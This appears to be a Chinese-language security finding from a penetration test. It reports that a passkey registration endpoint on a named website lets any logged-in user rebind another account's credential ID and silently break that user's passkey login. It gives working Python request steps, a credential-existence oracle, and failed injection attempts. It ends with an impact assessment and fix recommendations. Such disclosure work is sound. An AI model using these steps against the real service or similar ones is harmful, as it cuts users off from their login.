## 一句话

`POST /api/passkey/register/verify` 以 `credential.id` 为全局唯一键直接 upsert，**不校验该 credentialId 是否已被其他账号占用**。任何登录用户只要知道某 credentialId 字面值，即可用自己的公钥重新提交 attestation → `200 {"success":true}`，把该凭据从原账号"搬走"，致受害者 passkey 登录静默失效。

## 前置条件

- 两个可自行注册的 Bearer 账号（本站邮箱注册开放）。
- 前端主包明文公开的 64 位 `X-API-Key`（现取：`grep -oE '[0-9a-f]{64}' app.js | head -1`，随构建轮换）。
- 必须带浏览器 UA + `Origin: https://hsagame.store`（rpId 域，非主域）；否则 `403/162B`。
- 必须 IPv4 直连（`socket.getaddrinfo` 强制 `AF_INET`）；IPv6 出口回 `403/60B "Access Denied..."`。

## 核心链路（实测）

```python
# 1) 受害者 A 注册真实 ES256 凭据
r = sA.post(BASE+"/api/passkey/register/options", data="{}")   # 200/526B, user.id=b64url(uid)
chal = r.json()["challenge"]
# attestation: CBOR fmt=none, rpIdHash=sha256("hsagame.store"), flags=0x45,
#              credId=CRED_X, COSE ES256 公钥
sA.post(BASE+"/api/passkey/register/verify", json=body)         # 200/16B {"success":true}
sA.get(BASE+"/api/passkey/list")                                 # [{"id":137,...}]

# 2) 攻击者 E 对【同一 CRED_X】重注册，attestation 用 E 自己的新公钥
r = sE.post(BASE+"/api/passkey/register/options", data="{}")     # 200/526B, user.id=b64url(E.uid)
sE.post(BASE+"/api/passkey/register/verify", json=body_same_cid_own_pubkey)
# → 200/16B {"success":true}   ★ 服务端未拒绝"已被他人占用"

# 3) 归属已迁移
sA.get(BASE+"/api/passkey/list")   # id=137 消失
sE.get(BASE+"/api/passkey/list")   # 新增该条

# 4) 双方分别用私钥登录同一 CRED_X
# A 原私钥 + DER 签名 → 200/136B {"success":false, "Passkey နဲ့ ဝင်လို့ မရပါ"}
# E 自己的私钥        → 200/199B {"success":true,"token":"eyJ...","user_id":752940419}
```

可逆性：A 事后用原公钥重注册 CRED_X → `200 {"success":true}`，list 新增 id=140，E 侧条目消失。

## 配套：匿名 credentialId 存在性预言机（用于确认目标）

`POST /api/passkey/login/options {}` → `200/234B {challenge,sid,rpId:"hsagame.store",allowCredentials:[]}`；同一 sid/challenge + 70B 随机签名，只换 `credential.id`：
- 已注册 → `200 / 136B`（进入验签分支）
- 未注册 → `200 / 180B`（未绑定分支）

无需 Authorization/Cookie。**零频控**：30 连发 14.84s、30/30 全 200、0 个 429。
边界：空串 / "null" / 1000 字符 / 带 padding / 小写变体全落 180B ⇒ 精确字面匹配，无额外分叉。

## 危害边界（如实，勿夸大）

| 项 | 结论 |
|---|---|
| 账号接管 | **不成立**。登录结果恒为攻击者自己的 `uid`（实测 752940419） |
| body 注入 | `user_id`/`uid`/`sub`/`telegram_id`=站主 5935660758 全部被忽略 |
| 头注入 | `X-User-ID`/`X-User-Id`/`X-Uid` 被忽略；伪造 `X-Telegram-Init-Data` → `403/48B` |
| remove 越权 | 不成立。E 会话对 `{"id":135}`/`{"ids":[135]}`/`{"passkey_id":135}`/`{"credential_id":135}`/`{"user_id":"313394324","id":135}` 等 11 变体全 `{"success":true,"removed":0}` |
| 无/伪 Bearer | `list`/`remove`/`register/options` 一律 `401/27B` |
| 可枚举性 | credentialId 为 16B CSPRNG（128 位熵），**不可枚举**；须先经其它渠道获知字面值 |

⇒ 定 medium：鉴权/归属校验缺失导致的跨账号写操作（切断他人第二因子登录），不产生对受害者账号的会话能力。

## 修复建议

1. `register/verify`：若 `credential.id` 已存在且归属 ≠ 当前会话 uid，返回 409，禁止 upsert 覆盖。
2. `register/options`：`excludeCredentials` 补齐当前账号全部凭据，服务端对已存在 credId 前置拒绝。
3. 注册侧按 uid + 出口 IP 加频控。
4. `login/verify` 两分支响应统一（同码同长同文案），消除存在性预言机。
5. 对同一 credentialId 的跨 uid 重复注册记审计日志并告警。

## 原始工件

`/root/artex/data/tasks/175/i1438/`：`common.py`、`p1_oracle.py`、`p4_escalate.py`、`p7_rebind.py`、`p8_ratelimit.py`、`p9_edges.py`、`p10_header_owner.py`、`p11_remove_fuzz.py` 及同名 `.jsonl`（逐发原始 status/len/resp/req）。